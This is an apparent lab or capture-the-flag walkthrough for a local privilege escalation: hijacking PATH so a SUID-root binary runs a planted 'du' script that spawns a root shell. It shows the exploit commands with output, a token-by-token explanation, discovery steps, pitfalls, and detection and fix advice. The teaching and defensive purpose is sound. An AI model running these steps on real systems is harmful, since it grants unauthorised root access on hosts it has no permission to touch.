# C01 · Station C — PATH Hijack of a Custom SUID Binary · ★★☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[C01-Station-D-Command-Injection]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/logstats` (SUID root)
> **The bug:** a SUID-root tool runs `du` by bare name → put your `du` first in `$PATH` and root runs it.

`logstats` elevates to root, then shells out to `du` with no path — so you choose which `du` root executes. The SUID cousin of [[C02-Station-D-Cron-PATH-Hijack]], also indexed as [[C04-Station-A-SUID-PATH]].

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ cd /tmp
labuser1@target-suid:/tmp$ printf '#!/bin/bash\n/bin/bash -p\n' > du
labuser1@target-suid:/tmp$ chmod +x du
labuser1@target-suid:/tmp$ export PATH=/tmp:$PATH
labuser1@target-suid:/tmp$ /usr/local/bin/logstats
root@target-suid:/tmp# id
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
root@target-suid:/tmp# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `printf '#!/bin/bash\n/bin/bash -p\n' > du` | write a fake `du` that just spawns a shell |
| `/bin/bash -p` | keep the root EUID — without `-p` bash drops back to labuser1 |
| `chmod +x du` | the shell won't run it without the execute bit |
| `export PATH=/tmp:$PATH` | put `/tmp` **first** so your `du` is found before `/usr/bin/du` |
| `/usr/local/bin/logstats` | SUID root; its internal `system("du …")` now resolves to your `du` |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ ls -l /usr/local/bin/logstats
-rwsr-xr-x 1 root root 15520 ... /usr/local/bin/logstats
labuser1@target-suid:~$ strings /usr/local/bin/logstats | grep -E 'du |system'
du -sh /var/log 2>/dev/null
system
```

`find / -perm -4000 -type f 2>/dev/null` lists it among the SUID files; `ls -l` confirms root ownership and the `s` bit. `strings` is the smoking gun: `logstats` calls `du` — a **bare name, not `/usr/bin/du`** — through `system()`.

---

## 3. Why it works

`system("du …")` is really `execve("/bin/sh", "-c", "du …")` — the shell resolves the bare `du` through `$PATH`, left-to-right, first match wins. Because `logstats` ran `setuid(0); setgid(0)` before shelling out, that match runs as root.

`which` walks the same lookup the SUID binary's shell child does:

```bash
labuser1@target-suid:~$ which du
/usr/bin/du
labuser1@target-suid:~$ PATH=/tmp:$PATH which du
/tmp/du        # ← the script you just wrote
```

Whatever `which` finds, root's shell finds too.

---

## 4. Pitfalls

- **Appending instead of prepending** — `PATH=$PATH:/tmp` leaves `/usr/bin/du` winning. Always prepend: `PATH=/tmp:$PATH`.
- **Forgetting `-p`** → you get a shell, but as labuser1. (Here `logstats` also `setuid(0)`s, so `-p` is belt-and-braces — but always write it anyway.)
- **Missing shebang or `+x`** → the shell can't launch the fake `du`. Verify `ls -l /tmp/du` shows `-rwx…`.
- **`LD_PRELOAD`** → dead on SUID (`AT_SECURE`). The library-side equivalent is [[C01-Station-E-Shared-Object-Hijack]].

---

## 5. Detect & fix

- **Detect:** grep SUID binaries for bare-name shell-outs — any `system`/`popen`/`execlp`/`execvp` whose command is not an absolute path. Runtime: a root process exec'ing out of `/tmp` or another user-writable dir. Full recipes in [[Blue-Team-Playbook]].
- **Fix:** strip the bit (`chmod 0755 /usr/local/bin/logstats`); in code, call `du` by absolute path (`/usr/bin/du`), or skip the shell with `execve("/usr/bin/du", …)`, or reset `PATH` (`setenv("PATH","/usr/bin:/bin",1)`) before any `system`.

---

## 6. What you learned

- If root looks up a name and you control the list, you're root — the same shape as RUNPATH ([[C01-Station-E-Shared-Object-Hijack]]) and the cron PATH hijack ([[C02-Station-D-Cron-PATH-Hijack]]).
- `system(3)` is a shell call: every C program using it inherits the shell's `$PATH` lookup and metacharacters.
- Put `-p` on every SUID shell escape you ever write; see the same lesson in [[C01-Station-A-GTFOBins-find]].

> Next: [[C01-Station-D-Command-Injection]] · Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
